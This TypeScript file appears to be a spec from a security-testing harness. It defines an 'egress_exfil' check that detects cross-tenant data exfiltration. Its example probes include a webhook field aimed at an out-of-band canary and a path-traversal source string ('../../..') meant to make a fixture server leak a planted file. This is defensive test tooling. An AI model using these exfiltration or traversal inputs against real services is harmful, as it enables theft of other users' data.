/** The `egress_exfil` route spec (auto-discovered; `oracle-spec-registry.ts` compiles it at its `menuRank`). */
import type { RouteRow } from '../oracle-spec-row-helpers.ts'
import type { RouteCanSettle, RouteSelectMode } from '../oracle-module-contract.ts'
import {
  minted,
  singleProbe,
  soleArm,
  unwitnessed,
  type SealedRoundFacts,
} from '../prove-sealed-round-facts.ts'

export const spec: RouteRow = {
  isolation: { kind: 'token_unique' },
  nonAuthz: false,
  effectPlane: 'state',
  anonControlPolicy: 'none',
  preProbeIntent: 'none',
  menuRank: 170,
  personas: 'cross_tenant',
  route: ['egress_exfil', 'egress_exfil', 'cross_tenant_exfiltration'],
  summary:
    "a's request makes the target send b's seeded secret to a's out-of-band canary; a silent twin does not.",
  modes: [
    {
      spec: 'egress_exfil_webhook egress_exfil | victimCanary oobCanary | victimSetup > control > probe',
      ex: `const s = await kovo.control('victimSetup', () =>
  b.fetch('/fixture-a/notes', { method: 'POST', json: { body: kovo.mint('victimCanary') } }))
const own = await a.fetch('/fixture-a/notes', { method: 'POST', json: { body: 'own note' } })
const exportNote = async r =>
  a.fetch('/fixture-a/export', {
    method: 'POST',
    json: { noteId: (await r.json()).id, webhook: kovo.mint('oobCanary') },
  })
await kovo.control(() => exportNote(own))
await kovo.probe(() => exportNote(s))`,
    },
    {
      // Audit 12 unlock 2: the watched secret is the round's host-planted out-of-root file, never any principal's.
      spec: 'egress_exfil_fs_sentinel fs_sentinel_egress | fsSentinel oobCanary | control > probe',
      personas: 'any',
      ex: `const s = kovo.mint('fsSentinel', { webRoot: '/srv/fixture-c' })
const importFile = source =>
  a.fetch('/fixture-c/import', { method: 'POST', json: { source, notify: kovo.mint('oobCanary') } })
await kovo.control(() => importFile('notes.txt'))
await kovo.probe(() => importFile('../../..' + s.path))`,
    },
  ],
}

const seededVictim = (f: SealedRoundFacts): boolean =>
  minted(f, 'victimCanary') && soleArm(f, 'victimSetup') !== null

/**
 * Universal `kovo-run --prove` candidate: an OOB canary beside a watched secret (the owner's seeded canary, or the host's
 * planted file) and a silent control. A bare callback is `oob_custody`, which takes its witness.
 */
export const canSettle: RouteCanSettle = f =>
  unwitnessed(f) &&
  minted(f, 'oobCanary') &&
  singleProbe(f) !== null &&
  soleArm(f, 'control') !== null &&
  (seededVictim(f) || minted(f, 'fsSentinel'))

/** The planted file is the watched secret of a round that seeded no owner canary. */
export const selectMode: RouteSelectMode = f =>
  !seededVictim(f) && minted(f, 'fsSentinel') ? 'fs_sentinel_egress' : null
